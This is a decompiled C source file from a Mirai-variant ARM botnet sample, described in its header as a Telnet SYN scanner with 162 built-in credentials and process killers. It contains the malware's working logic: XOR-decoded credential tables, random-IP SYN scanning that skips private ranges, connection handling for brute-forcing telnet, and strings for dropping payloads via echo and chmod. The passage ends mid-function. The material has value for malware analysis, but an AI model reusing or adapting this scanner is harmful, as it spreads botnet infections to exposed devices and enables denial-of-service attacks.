/*
 * Wowowcow Mirai ARM7 — Telnet SYN scanner (162 creds) & process/tool killers (from v1 b741717c)
 * Auto-extracted clean module from Ghidra decompilation (no libc/glibc noise)
 */

// ---------------------------------------------------------
// Function: FUN_0004a920 @ 0004a920
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_0004a920(void)

{
  short sVar1;
  byte bVar2;
  char cVar3;
  char cVar4;
  undefined2 uVar5;
  longlong lVar6;
  undefined4 uVar7;
  undefined4 uVar8;
  undefined8 uVar9;
  undefined8 uVar10;
  undefined8 uVar11;
  undefined8 uVar12;
  undefined8 uVar13;
  undefined8 uVar14;
  undefined8 uVar15;
  undefined4 uVar16;
  undefined4 uVar17;
  undefined8 uVar18;
  undefined4 uVar19;
  undefined4 uVar20;
  undefined4 uVar21;
  undefined *puVar22;
  undefined1 uVar23;
  undefined2 uVar24;
  int iVar25;
  uint uVar26;
  int iVar27;
  undefined2 *puVar28;
  undefined4 *puVar29;
  uint uVar30;
  int iVar31;
  int iVar32;
  int iVar33;
  int iVar34;
  int iVar35;
  int iVar36;
  int iVar37;
  int iVar38;
  int iVar39;
  int iVar40;
  int *piVar41;
  uint *puVar42;
  uint uVar43;
  uint uVar44;
  int *piVar45;
  undefined1 *puVar46;
  undefined1 *puVar47;
  uint *puVar48;
  int *piVar49;
  char *pcVar50;
  byte bVar51;
  uint uVar52;
  undefined8 *puVar53;
  undefined8 *puVar54;
  undefined8 *extraout_r1;
  undefined8 *extraout_r1_00;
  undefined8 *extraout_r1_01;
  ushort *puVar55;
  int *piVar56;
  undefined4 *puVar57;
  int *piVar58;
  int *piVar59;
  int *piVar60;
  int *piVar61;
  byte *pbVar62;
  uint *puVar63;
  undefined4 *puVar64;
  char *pcVar65;
  uint *puVar66;
  char *pcVar67;
  uint *extraout_r1_02;
  uint *extraout_r1_03;
  char *pcVar68;
  undefined4 uVar69;
  char cVar70;
  ushort uVar71;
  uint uVar72;
  uint extraout_r2;
  uint extraout_r2_00;
  uint extraout_r2_01;
  uint extraout_r2_02;
  uint uVar73;
  uint *puVar74;
  char *pcVar75;
  uint uVar76;
  int *piVar77;
  uint *puVar78;
  undefined4 *puVar79;
  uint uVar80;
  uint uVar81;
  uint *puVar82;
  undefined *puVar83;
  undefined4 uVar84;
  uint uVar85;
  int *piVar86;
  uint uVar87;
  uint uVar88;
  uint uVar89;
  uint uVar90;
  uint uVar91;
  byte *pbVar92;
  uint uVar93;
  uint uVar94;
  bool bVar95;
  undefined1 auVar96 [16];
  undefined8 uVar97;
  undefined8 uStack_1a30;
  int local_19cc;
  int local_19c8;
  int local_19c4;
  uint local_19a4;
  uint *local_198c;
  uint local_1984;
  char local_1980 [2];
  undefined1 auStack_197e [2];
  int *piStack_197c;
  char cStack_1978;
  undefined2 uStack_1977;
  undefined5 uStack_1975;
  char local_1970 [8];
  char acStack_1968 [8];
  char local_1960 [4064];
  undefined8 local_980;
  undefined8 uStack_978;
  undefined8 local_970;
  undefined8 uStack_968;
  undefined8 local_960;
  undefined8 uStack_958;
  undefined8 local_950;
  undefined8 uStack_948;
  undefined8 local_940;
  undefined8 uStack_938;
  undefined8 local_930;
  undefined8 uStack_928;
  undefined8 local_920;
  undefined8 uStack_918;
  undefined8 local_910;
  undefined8 uStack_908;
  undefined8 local_900;
  undefined8 uStack_8f8;
  undefined8 local_8f0;
  undefined8 uStack_8e8;
  undefined8 local_8e0;
  undefined8 uStack_8d8;
  undefined8 local_8d0;
  undefined8 uStack_8c8;
  undefined8 local_8c0;
  undefined8 uStack_8b8;
  undefined8 local_8b0;
  undefined8 uStack_8a8;
  undefined8 local_8a0;
  undefined8 uStack_898;
  undefined8 local_890;
  undefined8 uStack_888;
  undefined8 local_880;
  undefined8 uStack_878;
  undefined1 auStack_86a [9];
  byte local_861;
  uint local_85e;
  uint local_85a;
  ushort local_856;
  ushort local_854;
  ushort local_84a;
  int local_280;
  undefined4 local_27c;
  undefined8 local_278 [34];
  undefined2 local_168 [2];
  undefined4 local_164;
  
  iVar25 = thunk_FUN_0005b8cc(0x67d);
  if (iVar25 == 0) {
LAB_0004a9d8:
    iVar25 = thunk_FUN_0005b8cc(0xdd1);
  }
  else {
    uVar26 = 0;
    do {
      *(undefined1 *)(iVar25 + uVar26) = (&DAT_00015eba)[uVar26 & 3] ^ (&DAT_000103d8)[uVar26];
      uVar26 = uVar26 + 1;
    } while (uVar26 != 0x67c);
    iVar27 = FUN_0005c750(DAT_000867f8,DAT_000867fc * 0x10 + 0x10);
    if (iVar27 != 0) {
      puVar28 = (undefined2 *)(iVar27 + DAT_000867fc * 0x10);
      DAT_000867f8 = iVar27;
      *puVar28 = 8;
      *(undefined4 *)(puVar28 + 2) = 0;
      *(undefined1 *)(puVar28 + 1) = 2;
      *(int *)(puVar28 + 6) = iVar25;
      puVar28[4] = 0x67c;
      DAT_000867fc = DAT_000867fc + 1;
      goto LAB_0004a9d8;
    }
    thunk_FUN_0005ae1c(iVar25);
    iVar25 = thunk_FUN_0005b8cc(0xdd1);
  }
  if (iVar25 != 0) {
    uVar26 = 0;
    do {
      *(undefined1 *)(iVar25 + uVar26) = (&DAT_00015eba)[uVar26 & 3] ^ (&DAT_00011437)[uVar26];
      uVar26 = uVar26 + 1;
    } while (uVar26 != 0xdd0);
    iVar27 = FUN_0005c750(DAT_000867f8,DAT_000867fc * 0x10 + 0x10);
    if (iVar27 == 0) {
      thunk_FUN_0005ae1c(iVar25);
    }
    else {
      puVar28 = (undefined2 *)(iVar27 + DAT_000867fc * 0x10);
      DAT_000867f8 = iVar27;
      *puVar28 = 8;
      *(undefined4 *)(puVar28 + 2) = 0;
      *(undefined1 *)(puVar28 + 1) = 1;
      *(int *)(puVar28 + 6) = iVar25;
      puVar28[4] = 0xdd0;
      DAT_000867fc = DAT_000867fc + 1;
    }
  }
  iVar25 = thunk_FUN_0005b8cc(0x441);
  if (iVar25 == 0) {
LAB_0004ab20:
    iVar25 = thunk_FUN_0005b8cc(0x5fd);
  }
  else {
    uVar26 = 0;
    do {
      *(undefined1 *)(iVar25 + uVar26) = (&DAT_00015eba)[uVar26 & 3] ^ (&DAT_00015564)[uVar26];
      uVar26 = uVar26 + 1;
    } while (uVar26 != 0x440);
    iVar27 = FUN_0005c750(DAT_000867f8,DAT_000867fc * 0x10 + 0x10);
    if (iVar27 != 0) {
      puVar28 = (undefined2 *)(iVar27 + DAT_000867fc * 0x10);
      DAT_000867f8 = iVar27;
      *puVar28 = 0x28;
      *(undefined4 *)(puVar28 + 2) = 4;
      *(undefined1 *)(puVar28 + 1) = 1;
      *(int *)(puVar28 + 6) = iVar25;
      puVar28[4] = 0x440;
      DAT_000867fc = DAT_000867fc + 1;
      goto LAB_0004ab20;
    }
    thunk_FUN_0005ae1c(iVar25);
    iVar25 = thunk_FUN_0005b8cc(0x5fd);
  }
  if (iVar25 != 0) {
    uVar26 = 0;
    do {
      *(undefined1 *)(iVar25 + uVar26) = (&DAT_00015eba)[uVar26 & 3] ^ (&DAT_00010e3a)[uVar26];
      uVar26 = uVar26 + 1;
    } while (uVar26 != 0x5fc);
    iVar27 = FUN_0005c750(DAT_000867f8,DAT_000867fc * 0x10 + 0x10);
    if (iVar27 == 0) {
      thunk_FUN_0005ae1c(iVar25);
    }
    else {
      puVar28 = (undefined2 *)(iVar27 + DAT_000867fc * 0x10);
      DAT_000867f8 = iVar27;
      *puVar28 = 0x28;
      *(undefined4 *)(puVar28 + 2) = 5;
      *(undefined1 *)(puVar28 + 1) = 1;
      *(int *)(puVar28 + 6) = iVar25;
      puVar28[4] = 0x5fc;
      DAT_000867fc = DAT_000867fc + 1;
    }
  }
  iVar25 = thunk_FUN_0005b8cc(0x515);
  if (iVar25 != 0) {
    uVar26 = 0;
    do {
      *(undefined1 *)(iVar25 + uVar26) = (&DAT_00015eba)[uVar26 & 3] ^ (&DAT_000159a5)[uVar26];
      uVar26 = uVar26 + 1;
    } while (uVar26 != 0x514);
    iVar27 = FUN_0005c750(DAT_000867f8,DAT_000867fc * 0x10 + 0x10);
    if (iVar27 == 0) {
      thunk_FUN_0005ae1c(iVar25);
      iVar25 = thunk_FUN_0005b8cc(0x3e5);
      goto joined_r0x0004ac7c;
    }
    puVar28 = (undefined2 *)(iVar27 + DAT_000867fc * 0x10);
    DAT_000867f8 = iVar27;
    *puVar28 = 0x28;
    *(undefined4 *)(puVar28 + 2) = 7;
    *(undefined1 *)(puVar28 + 1) = 1;
    *(int *)(puVar28 + 6) = iVar25;
    puVar28[4] = 0x514;
    DAT_000867fc = DAT_000867fc + 1;
  }
  iVar25 = thunk_FUN_0005b8cc(0x3e5);
joined_r0x0004ac7c:
  if (iVar25 != 0) {
    uVar26 = 0;
    do {
      *(undefined1 *)(iVar25 + uVar26) = (&DAT_00015eba)[uVar26 & 3] ^ (&DAT_00010a55)[uVar26];
      uVar26 = uVar26 + 1;
    } while (uVar26 != 0x3e4);
    iVar27 = FUN_0005c750(DAT_000867f8,DAT_000867fc * 0x10 + 0x10);
    if (iVar27 == 0) {
      thunk_FUN_0005ae1c(iVar25);
    }
    else {
      puVar28 = (undefined2 *)(iVar27 + DAT_000867fc * 0x10);
      DAT_000867f8 = iVar27;
      *puVar28 = 0x27;
      *(undefined4 *)(puVar28 + 2) = 0;
      *(undefined1 *)(puVar28 + 1) = 1;
      *(int *)(puVar28 + 6) = iVar25;
      puVar28[4] = 0x3e4;
      DAT_000867fc = DAT_000867fc + 1;
    }
  }
  DAT_00083218 = FUN_0005d5d4();
  if ((0 < DAT_00083218) || (DAT_00083218 == -1)) {
    return;
  }
  uVar26 = FUN_00051bac();
  uVar97 = FUN_00062d38();
  DAT_0008685c = (int)((ulonglong)uVar97 >> 0x20);
  DAT_00086858 = (uint)uVar97;
  iVar25 = 0x200;
  DAT_00086804 = FUN_0005aa20(0x200,0x43c);
  puVar29 = (undefined4 *)(DAT_00086804 + 0xc);
  do {
    puVar29[-3] = 0xffffffff;
    iVar25 = iVar25 + -1;
    *puVar29 = 0;
    puVar29 = puVar29 + 0x10f;
  } while (iVar25 != 0);
  iVar25 = FUN_0005d44c(2,3,6);
  DAT_0008321c = iVar25;
  if (iVar25 != -1) {
    uVar30 = FUN_0005a8bc(iVar25,3,0);
    FUN_0005a8bc(iVar25,4,uVar30 | 0x800);
    local_280 = 1;
    iVar25 = FUN_0005d34c(DAT_0008321c,0,3,&local_280,4);
    if (iVar25 == 0) {
      local_1984 = DAT_00086878;
      uVar30 = DAT_00086868;
      uVar52 = DAT_00086880;
      uVar76 = DAT_00086870;
      uVar85 = DAT_00086874;
      uVar93 = (uint)DAT_0008687c;
      uVar88 = DAT_0008686c;
      uVar89 = DAT_00086884;
      do {
        uVar80 = uVar76 ^ uVar52;
        uVar73 = uVar93 ^ uVar88;
        uVar93 = uVar73 ^ (uVar85 << 0x11 | uVar76 >> 0xf);
        uVar72 = uVar85 ^ uVar89;
        uVar91 = uVar80 ^ uVar30;
        uVar89 = uVar80 << 0xd | uVar72 >> 0x13;
        uVar80 = uVar72 << 0xd | uVar80 >> 0x13;
        uVar88 = uVar72 ^ uVar88;
        uVar85 = uVar73 ^ uVar85;
        uVar73 = local_1984 ^ uVar30;
        uVar72 = uVar52 + uVar30;
        local_1984 = uVar73 ^ uVar76 << 0x11;
        uVar81 = uVar72 & 0xffff;
        uVar76 = uVar73 ^ uVar76;
        uVar73 = FUN_0005d280(uVar81);
        uVar30 = uVar91;
        uVar52 = uVar80;
      } while (uVar73 < 0x400);
      DAT_000868e0 = CONCAT11(DAT_000868e0._1_1_,0x45);
      DAT_000868e2 = FUN_0005d1a8(0x28);
      DAT_000868e8 = 0x640;
      DAT_000868e4 = (short)uVar80 + (short)uVar91;
      uVar89 = uVar85 ^ uVar89;
      uVar90 = uVar93 ^ uVar88 ^ (uVar85 << 0x11 | uVar76 >> 0xf) ^ uVar89 ^ uVar88;
      uVar85 = uVar93 ^ uVar88 ^ uVar85;
      uVar30 = FUN_0005d1a8(0x17);
      puVar22 = PTR_DAT_00015f14;
      uVar21 = DAT_00015f10;
      uVar20 = DAT_00015f0c;
      uVar19 = DAT_00015f08;
      uVar18 = DAT_00015ef8;
      puVar29 = DAT_00015538._4_4_;
      uVar17 = _UNK_00015534;
      uVar16 = ram0x00015530;
      uVar15 = s__f____chmod_777_000153d8._8_8_;
      uVar14 = s__f____chmod_777_000153d8._0_8_;
      uVar13 = s__f____cd_000153c8._0_8_;
      uVar12 = s_echo__ne___000153a8._0_8_;
      uVar11 = s_cp__bin_echo__f_2>_dev_null__ech_00015380._32_8_;
      uVar10 = s_cp__bin_echo__f_2>_dev_null__ech_00015380._24_8_;
      uVar9 = s_cp__bin_echo__f_2>_dev_null__ech_00015380._16_8_;
      uVar8 = s_cp__bin_echo__f_2>_dev_null__ech_00015380._4_4_;
      uVar7 = s_cp__bin_echo__f_2>_dev_null__ech_00015380._0_4_;
      uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
      uVar80 = uVar76 ^ uVar80;
      uVar94 = uVar80 ^ uVar91;
      uVar93 = local_1984 ^ uVar91 ^ uVar76 << 0x11 ^ uVar94;
      uVar76 = local_1984 ^ uVar91 ^ uVar76;
      DAT_00086870 = uVar93 ^ uVar76;
      uVar52 = uVar89 << 0xd | uVar80 >> 0x13;
      uVar80 = uVar85 ^ (uVar80 << 0xd | uVar89 >> 0x13);
      uVar73 = uVar76 ^ uVar52;
      DAT_00086878 = uVar93 ^ uVar76 << 0x11;
      DAT_0008686c = uVar80 ^ uVar89 ^ uVar88;
      DAT_00086884 = uVar73 << 0xd | uVar80 >> 0x13;
      DAT_00086868 = uVar73 ^ uVar94;
      piVar86 = (int *)(uVar90 ^ (uVar85 << 0x11 | uVar76 >> 0xf));
      DAT_00086880 = uVar80 << 0xd | uVar73 >> 0x13;
      DAT_00086902 = (short)uVar52 + (short)uVar94;
      DAT_00086900 = DAT_00086900 & 0xff5f | 0x250;
      uVar5 = (undefined2)uVar30;
      DAT_000868f4 = (ushort)uVar72;
      DAT_00086874 = uVar90 ^ uVar85;
      DAT_0008687c = piVar86;
      DAT_000868f6 = uVar5;
      do {
        DAT_0008685c = (int)((ulonglong)uVar97 >> 0x20);
        DAT_00086858 = (uint)uVar97;
        local_280 = 0;
        if ((int)DAT_00086808 < 0x200) {
          iVar25 = 0x200 - (int)DAT_00086808;
          iVar27 = FUN_0005d1a8(0x14);
          do {
            DAT_000868e4 = (short)DAT_00086880 + (short)DAT_00086868;
            uVar85 = DAT_00086870 ^ DAT_00086880;
            uVar93 = DAT_00086878 ^ DAT_00086868;
            DAT_00086878 = uVar93 ^ DAT_00086870 << 0x11;
            uVar76 = DAT_00086874 ^ DAT_00086884;
            DAT_00086884 = uVar85 << 0xd | uVar76 >> 0x13;
            uVar52 = (uint)DAT_0008687c ^ DAT_0008686c;
            DAT_0008687c = (int *)(uVar52 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf));
            DAT_0008686c = uVar76 ^ DAT_0008686c;
            DAT_00086874 = uVar52 ^ DAT_00086874;
            DAT_00086870 = uVar93 ^ DAT_00086870;
            uVar52 = uVar85 ^ DAT_00086868;
            uVar76 = uVar76 << 0xd | uVar85 >> 0x13;
            do {
              do {
                uVar88 = DAT_00086870 ^ uVar76;
                uVar93 = (uint)DAT_0008687c ^ DAT_0008686c;
                DAT_0008687c = (int *)(uVar93 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf));
                uVar85 = DAT_00086874 ^ DAT_00086884;
                DAT_00086874 = uVar93 ^ DAT_00086874;
                DAT_00086884 = uVar88 << 0xd | uVar85 >> 0x13;
                DAT_00086880 = uVar85 << 0xd | uVar88 >> 0x13;
                DAT_00086868 = uVar88 ^ uVar52;
                uVar88 = DAT_00086878 ^ uVar52;
                uVar93 = uVar76 + uVar52;
                DAT_00086878 = uVar88 ^ DAT_00086870 << 0x11;
                DAT_0008686c = uVar85 ^ DAT_0008686c;
                DAT_00086870 = uVar88 ^ DAT_00086870;
                uVar85 = uVar93 & 0xff;
                uVar52 = DAT_00086868;
                uVar76 = DAT_00086880;
              } while (uVar85 == 0);
            } while ((((((uVar85 == 10) || (uVar85 == 0x7f)) ||
                       (uVar88 = uVar93 * 0x10000 >> 0x18, (uVar93 & 0xf0ff) == 0x10ac)) ||
                      (uVar85 == 0xc0 && uVar88 == 0xa8)) ||
                     ((uVar85 == 100 && (uVar88 - 0x40 < 0x3f)))) ||
                    ((0xdf < uVar85 ||
                     (((uVar93 & 0xfeff) == 0x12c6 || (uVar85 == 0xa9 && uVar88 == 0xfe))))));
            DAT_000868ec = uVar26;
            piVar86 = (int *)FUN_0005d1a0(uVar93 * 0x1000000 | (uVar93 >> 8 & 0xff) << 0x10 |
                                          (uVar93 >> 0x10 & 0xff) << 8 | uVar93 >> 0x18);
            DAT_000868ea = 0;
            DAT_000868f0 = piVar86;
            iVar31 = FUN_0005d280(DAT_000868e0);
            iVar32 = FUN_0005d280(DAT_000868e2);
            iVar33 = FUN_0005d280(DAT_000868e4);
            iVar34 = FUN_0005d280(DAT_000868e6);
            iVar35 = FUN_0005d280(DAT_000868e8);
            iVar36 = FUN_0005d280(DAT_000868ea);
            iVar37 = FUN_0005d280(DAT_000868ec & 0xffff);
            iVar38 = FUN_0005d280(DAT_000868ec._2_2_);
            iVar39 = FUN_0005d280((uint)DAT_000868f0 & 0xffff);
            iVar40 = FUN_0005d280(DAT_000868f0._2_2_);
            uVar52 = iVar31 + iVar32 + iVar33 + iVar34 + iVar35 + iVar36 + iVar37 + iVar38 + iVar39
                     + iVar40;
            if (0xffff < uVar52) {
              do {
                uVar52 = (uVar52 >> 0x10) + (uVar52 & 0xffff);
              } while (uVar52 >> 0x10 != 0);
            }
            DAT_000868ea = ~(ushort)uVar52;
            uVar85 = (uint)DAT_000868f4;
            uVar52 = (uint)DAT_00086906;
            uVar76 = (uint)DAT_00086902;
            uVar89 = (uint)DAT_00086900;
            uVar88 = (uint)DAT_000868fe;
            uVar93 = (uint)DAT_000868fc;
            DAT_000868f6 = uVar5;
            DAT_000868f8 = piVar86;
            iVar31 = FUN_0005d1a8(DAT_000868e8._1_1_);
            uVar52 = uVar30 + ((uint)piVar86 >> 0x10) + ((uint)piVar86 & 0xffff) + iVar27 +
                     (uVar26 >> 0x10) + (uVar26 & 0xffff) + uVar85 + ((uint)piVar86 & 0xffff) +
                     ((uint)piVar86 >> 0x10) + uVar93 + uVar88 + uVar89 + uVar76 + uVar52 + iVar31;
            if (0xffff < uVar52) {
              do {
                uVar52 = (uVar52 >> 0x10) + (uVar52 & 0xffff);
              } while (uVar52 >> 0x10 != 0);
            }
            DAT_00086904 = ~(ushort)uVar52;
            local_1980[0] = '\x02';
            local_1980[1] = '\0';
            auStack_197e = (undefined1  [2])uVar5;
            piStack_197c = piVar86;
            FUN_0005d31c(DAT_0008321c,&DAT_000868e0,0x28,0x4000,local_1980,0x10);
            uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
            local_280 = local_280 + 1;
          } while (local_280 < iVar25);
        }
        DAT_00086800 = 0;
LAB_0004b498:
        DAT_0008685c = (int)((ulonglong)uVar97 >> 0x20);
        DAT_00086858 = (uint)uVar97;
        uVar52 = FUN_0005d2b8(DAT_0008321c,auStack_86a,0x5ea,0x40,0,0);
        iVar25 = DAT_00086804;
        if (0 < (int)uVar52) {
          uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
          if (0x27 < uVar52) {
            uVar52 = local_85a;
            if (local_85a == uVar26) {
              uVar52 = (uint)local_861;
            }
            uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
            if ((((local_85a == uVar26 && uVar52 == 6) &&
                 (uVar97 = CONCAT44(DAT_0008685c,DAT_00086858), local_856 == uVar30)) &&
                (uVar97 = CONCAT44(DAT_0008685c,DAT_00086858), local_854 == uVar81)) &&
               ((uVar97 = CONCAT44(DAT_0008685c,DAT_00086858), (local_84a & 0x1700) == 0x1200 &&
                (uVar97 = CONCAT44(DAT_0008685c,DAT_00086858), DAT_00086800 < 0x200)))) {
              piVar77 = (int *)(DAT_00086800 * 0x43c + DAT_00086804 + 0xc);
              iVar27 = DAT_00086800;
              do {
                if (*piVar77 == 0) {
                  piVar86 = (int *)(iVar27 * 0x43c + DAT_00086804);
                  DAT_00086800 = iVar27;
                  *(undefined2 *)(piVar86 + 0x10c) = 0x100;
                  piVar86[0x107] = 0;
                  piVar86[0x108] = 0;
                  uVar76 = DAT_00086880;
                  uVar52 = DAT_00086868;
                  uVar85 = DAT_00086870 ^ DAT_00086880;
                  uVar93 = DAT_00086874 ^ DAT_00086884;
                  uVar88 = DAT_00086878 ^ DAT_00086868;
                  DAT_00086878 = uVar88 ^ DAT_00086870 << 0x11;
                  DAT_00086880 = uVar93 << 0xd | uVar85 >> 0x13;
                  DAT_00086884 = uVar85 << 0xd | uVar93 >> 0x13;
                  uVar89 = (uint)DAT_0008687c ^ DAT_0008686c;
                  DAT_0008687c = (int *)(uVar89 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf));
                  DAT_00086874 = uVar89 ^ DAT_00086874;
                  DAT_00086868 = uVar85 ^ DAT_00086868;
                  DAT_0008686c = uVar93 ^ DAT_0008686c;
                  DAT_00086870 = uVar88 ^ DAT_00086870;
                  piVar86[0x10d] = 0;
                  piVar86[2] = (uVar76 + uVar52 & 0xf) + 0xf;
                  *(undefined2 *)(piVar86 + 5) = uVar5;
                  piVar86[4] = local_85e;
                  if (*(int *)(iVar25 + iVar27 * 0x43c) != -1) {
                    FUN_00062d9c();
                  }
                  iVar25 = FUN_0005d44c(2,1,0);
                  *piVar86 = iVar25;
                  uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
                  if (iVar25 != -1) {
                    piVar86[0x109] = 0;
                    piVar86[0x10a] = 0;
                    piVar86[0x10b] = 0;
                    FUN_00061140(piVar86 + 6,0,0x404);
                    uVar52 = FUN_0005a8bc(iVar25,3,0);
                    FUN_0005a8bc(iVar25,4,uVar52 | 0x800);
                    *piVar77 = 1;
                    auStack_197e = SUB42(piVar86[5],0);
                    piVar86[1] = DAT_00086858;
                    piStack_197c = (int *)piVar86[4];
                    local_1980[0] = '\x02';
                    local_1980[1] = '\0';
                    FUN_0005d0ec(*piVar86,local_1980);
                    uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
                  }
                  break;
                }
                iVar27 = iVar27 + 1;
                piVar77 = piVar77 + 0x10f;
                uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
              } while (iVar27 != 0x200);
            }
          }
          goto LAB_0004b498;
        }
        uVar97 = FUN_00062d38();
        local_970 = 0;
        uStack_968 = 0;
        iVar27 = 0;
        iVar31 = 0x200;
        uVar52 = 0;
        local_8f0 = 0;
        uStack_8e8 = 0;
        local_960 = 0;
        uStack_958 = 0;
        local_8e0 = 0;
        uStack_8d8 = 0;
        local_950 = 0;
        uStack_948 = 0;
        local_8d0 = 0;
        uStack_8c8 = 0;
        local_940 = 0;
        uStack_938 = 0;
        local_8c0 = 0;
        uStack_8b8 = 0;
        local_930 = 0;
        uStack_928 = 0;
        local_8b0 = 0;
        uStack_8a8 = 0;
        local_920 = 0;
        uStack_918 = 0;
        local_8a0 = 0;
        uStack_898 = 0;
        local_910 = 0;
        uStack_908 = 0;
        local_890 = 0;
        uStack_888 = 0;
        puVar54 = &local_880;
        DAT_00086808 = (undefined8 *)0x0;
        local_880 = 0;
        uStack_878 = 0;
        local_900 = 0;
        uStack_8f8 = 0;
        iVar25 = DAT_00086804;
        do {
          DAT_0008685c = (int)((ulonglong)uVar97 >> 0x20);
          DAT_00086858 = (uint)uVar97;
          uVar76 = *(uint *)(iVar25 + iVar27);
          if (uVar76 != 0xffffffff) {
            piVar86 = (int *)(iVar25 + iVar27);
            puVar54 = (undefined8 *)piVar86[3];
          }
          if (uVar76 != 0xffffffff && puVar54 != (undefined8 *)0x0) {
            uVar85 = piVar86[1];
            uVar93 = piVar86[2];
            iVar33 = DAT_0008685c - (((int)uVar85 >> 0x1f) + (uint)(DAT_00086858 < uVar85));
            bVar95 = uVar93 < DAT_00086858 - uVar85;
            iVar32 = (int)uVar93 >> 0x1f;
            if ((int)(iVar32 - (iVar33 + (uint)bVar95)) < 0 ==
                (SBORROW4(iVar32,iVar33) != SBORROW4(iVar32 - iVar33,(uint)bVar95))) {
              puVar53 = &local_8f0;
              if (puVar54 == (undefined8 *)0x1) {
                puVar53 = &local_970;
              }
              piVar86 = (int *)(*(uint *)((int)puVar53 + (uVar76 >> 5) * 4) | 1 << (uVar76 & 0x1f));
              *(int **)((int)puVar53 + (uVar76 >> 5) * 4) = piVar86;
              puVar54 = (undefined8 *)((int)DAT_00086808 + 1);
              DAT_00086808 = puVar54;
              if ((int)uVar52 < (int)uVar76) {
                uVar52 = uVar76;
              }
            }
            else {
              iVar32 = iVar25;
              if (-1 < (int)uVar76) {
                FUN_00062d9c();
                uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
                puVar54 = extraout_r1;
                iVar32 = DAT_00086804;
              }
              DAT_0008685c = (int)((ulonglong)uVar97 >> 0x20);
              DAT_00086858 = (uint)uVar97;
              if (piVar86[0x109] != 0) {
                thunk_FUN_0005ae1c();
                piVar86[0x109] = 0;
                piVar86[0x10a] = 0;
                piVar86[0x10b] = 0;
                uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
                puVar54 = extraout_r1_00;
              }
              DAT_0008685c = (int)((ulonglong)uVar97 >> 0x20);
              DAT_00086858 = (uint)uVar97;
              if (piVar86[0x10d] != 0) {
                thunk_FUN_0005ae1c();
                piVar86[0x10d] = 0;
                *(undefined1 *)(piVar86 + 0x10c) = 0;
                uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
                puVar54 = extraout_r1_01;
              }
              DAT_0008685c = (int)((ulonglong)uVar97 >> 0x20);
              DAT_00086858 = (uint)uVar97;
              piVar86[3] = 0;
              *(undefined4 *)(iVar25 + iVar27) = 0xffffffff;
              uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
              iVar25 = iVar32;
            }
          }
          DAT_0008685c = (int)((ulonglong)uVar97 >> 0x20);
          DAT_00086858 = (uint)uVar97;
          iVar27 = iVar27 + 0x43c;
          iVar31 = iVar31 + -1;
        } while (iVar31 != 0);
        if (DAT_00086808 != (undefined8 *)0x0) {
          local_980 = DAT_0004ba40;
          uStack_978 = DAT_0004ba48;
          FUN_0005dad8(uVar52 + 1,&local_8f0,&local_970);
          local_19c4 = 0;
          local_19c8 = 0x1c;
          piVar86 = (int *)0x0;
          local_19cc = 0x1b;
          do {
            puVar74 = (uint *)(DAT_00086804 + (int)piVar86 * 0x43c);
            uVar52 = *puVar74;
            if (uVar52 != 0xffffffff) {
              iVar25 = (int)piVar86 * 0x43c + DAT_00086804;
              piVar77 = (int *)(iVar25 + 0xc);
              if (*piVar77 != 0) {
                if ((*(uint *)((int)&local_970 + (uVar52 >> 5) * 4) & 1 << (uVar52 & 0x1f)) == 0) {
                  if ((*(uint *)((int)&local_8f0 + (uVar52 >> 5) * 4) & 1 << (uVar52 & 0x1f)) != 0)
                  {
                    puVar55 = (ushort *)(iVar25 + 0x41c);
                    piVar56 = (int *)(iVar25 + 0x438);
                    puVar57 = (undefined4 *)(iVar25 + 0x42c);
                    piVar58 = (int *)(iVar25 + 0x428);
                    piVar59 = (int *)(iVar25 + 0x424);
                    piVar60 = (int *)(iVar25 + 0x434);
                    piVar61 = (int *)(iVar25 + 0x420);
                    pbVar62 = (byte *)(iVar25 + 0x430);
                    puVar63 = (uint *)(iVar25 + 0x10);
                    puVar28 = (undefined2 *)(iVar25 + 0x14);
                    puVar64 = (undefined4 *)(iVar25 + 4);
                    pcVar65 = (char *)(iVar25 + 0x1c);
                    puVar66 = (uint *)(iVar25 + 0x18);
                    iVar27 = DAT_00086804 + local_19cc;
                    iVar31 = DAT_00086804 + local_19c8;
                    iVar32 = DAT_00086804 + local_19c4;
                    piVar41 = (int *)FUN_0005a858();
LAB_0004bb50:
                    puVar82 = (uint *)0x41;
                    if (*puVar66 == 0x400) {
                      FUN_00060ddc(pcVar65,iVar25 + 0x11c,0x300);
                      *puVar66 = 0x300;
                    }
                    *piVar41 = 0;
                    iVar33 = *piVar77;
                    uVar76 = *puVar66;
                    uVar52 = FUN_0005d288(*puVar74,pcVar65 + uVar76,0x400 - uVar76,0x4000);
                    if ((iVar33 == 8) || ((int)uVar52 < 1)) {
                      if (uVar52 != 0) goto LAB_0004bcec;
                      *piVar41 = 0x68;
                    }
                    else {
                      uVar85 = 0;
                      if (0xf < uVar52) {
                        uVar85 = uVar52 & 0xfffffff0;
                        uVar93 = 0;
                        do {
                          iVar33 = iVar32 + uVar76 + uVar93;
                          uVar93 = uVar93 + 0x10;
                          auVar96 = VectorCompareEqual(*(undefined1 (*) [16])(iVar33 + 0x1c),0,1);
                          if ((auVar96 & (undefined1  [16])0x1) != (undefined1  [16])0x0) {
                            (*(undefined1 (*) [16])(iVar33 + 0x1c))[0] = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x100) != (undefined1  [16])0x0) {
                            *(undefined1 *)(iVar33 + 0x1d) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x10000) != (undefined1  [16])0x0) {
                            *(undefined1 *)(iVar33 + 0x1e) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x1000000) != (undefined1  [16])0x0) {
                            *(undefined1 *)(iVar33 + 0x1f) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x100000000) != (undefined1  [16])0x0) {
                            *(undefined1 *)(iVar33 + 0x20) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x10000000000) != (undefined1  [16])0x0)
